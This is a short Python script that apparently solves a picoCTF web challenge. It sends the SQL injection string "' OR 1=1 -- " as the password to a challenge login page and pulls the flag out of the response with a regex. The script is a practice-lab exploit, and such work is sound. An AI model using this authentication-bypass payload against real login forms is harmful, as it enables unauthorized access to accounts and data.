import requests
import re

def flagExtractor(raw_response) -> str:
    pure_flag = re.search(r"picoCTF\{.*?\}", raw_response)
    printable = pure_flag.group()
    return printable

def main():
    URL = "http://fickle-tempest.picoctf.net:63922/login.php"
    DATA = {"username": "myun", "password": "' OR 1=1 -- "}
    resp = requests.post(URL, data=DATA)
    print(flagExtractor(resp.text))

if __name__ == "__main__":
    main()